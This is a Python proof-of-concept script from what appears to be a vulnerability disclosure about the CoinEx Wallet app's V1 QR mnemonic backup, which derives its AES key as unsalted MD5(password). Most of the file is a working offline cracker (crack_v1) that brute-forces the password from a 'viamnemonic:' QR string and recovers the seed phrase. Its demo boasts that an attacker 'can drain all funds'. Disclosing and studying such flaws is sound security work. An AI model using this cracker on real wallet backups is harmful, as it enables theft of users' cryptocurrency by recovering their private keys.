#!/usr/bin/env python3
"""
PoC: CoinEx Wallet V1 QR Mnemonic Backup — Weak Key Derivation
File: com/viabtc/wallet/util/wallet/StoredKeyUtil.java:685,773

Vulnerability:
  AES-CBC encryption of mnemonic seed phrase using key = MD5(password).
  - No salt, no iterations (no KDF)
  - MD5 is fast to brute-force (billions/sec on GPU)
  - V1 format ("viamnemonic:" prefix) still accepted by decryptQRMnemonic()

Attack scenario:
  1. Attacker obtains V1-encrypted QR backup (cloud backup, shared QR, intercepted scan)
  2. Brute-forces password offline at MD5 speed
  3. Recovers mnemonic → full wallet private key theft

V2 format uses SCRYPT(4096,8,6) + keccak256 HMAC + AES-CTR (proper).
V1 remains in production code and is dispatched when prefix is "viamnemonic:".

Evidence: com/viabtc/wallet/util/wallet/StoredKeyUtil.java:685 (decrypt), :773 (encrypt)
         com/viabtc/wallet/util/wallet/StoredKeyUtils.java:50-53 (V1 dispatch)
"""
import hashlib, os, base64, sys
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad

def encrypt_v1(mnemonic: str, password: str) -> str:
    """Replicates StoredKeyUtil.encryptQRMnemonic exactly."""
    key = hashlib.md5(password.encode()).digest()  # 16 bytes, no salt, no KDF
    iv = os.urandom(16)
    cipher = AES.new(key, AES.MODE_CBC, iv)
    ct = cipher.encrypt(pad(mnemonic.encode(), 16))
    blob = ct + iv  # IV appended to ciphertext (correct, but key is weak)
    return f"viamnemonic:{base64.b64encode(blob).decode()}"

def crack_v1(qr_code: str, wordlist: list) -> str | None:
    """Brute-forces V1 QR backup password."""
    assert qr_code.startswith("viamnemonic:")
    blob = base64.b64decode(qr_code[len("viamnemonic:"):])
    ct, iv = blob[:-16], blob[-16:]
    for pw in wordlist:
        key = hashlib.md5(pw.encode()).digest()
        try:
            cipher = AES.new(key, AES.MODE_CBC, iv)
            pt = unpad(cipher.decrypt(ct), 16).decode()
            # Validate: mnemonics are lowercase words
            if all(w.islower() for w in pt.split()):
                return pt
        except:
            pass
    return None

if __name__ == "__main__":
    # Demo: encrypt with weak password, crack instantly
    mnemonic = "abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon about"
    password = "password123"
    qr = encrypt_v1(mnemonic, password)
    print(f"Encrypted QR: {qr[:70]}...")
    print(f"Password used: {password}")
    
    # Attacker brute-forces with small dictionary
    wordlist = ["123456", "password", "password123", "qwerty", "letmein", "admin", "welcome"]
    recovered = crack_v1(qr, wordlist)
    if recovered:
        print(f"\n[CRACKED] Recovered mnemonic: {recovered}")
        print(f"[IMPACT] Full wallet private key theft — attacker can drain all funds")
    else:
        print("Not in wordlist (use larger list/hashcat in real attack)")
    
    # Speed comparison
    import time
    t0 = time.time()
    for i in range(100000):
        hashlib.md5(f"test{i}".encode()).digest()
    speed = 100000 / (time.time() - t0)
    print(f"\nBrute-force speed: {speed:.0f} MD5/s (single-thread Python)")
    print(f"GPU estimate: ~10-50 billion MD5/s → 8-char password in minutes")
    print(f"V2 (scrypt) would be ~1000x slower to brute-force")
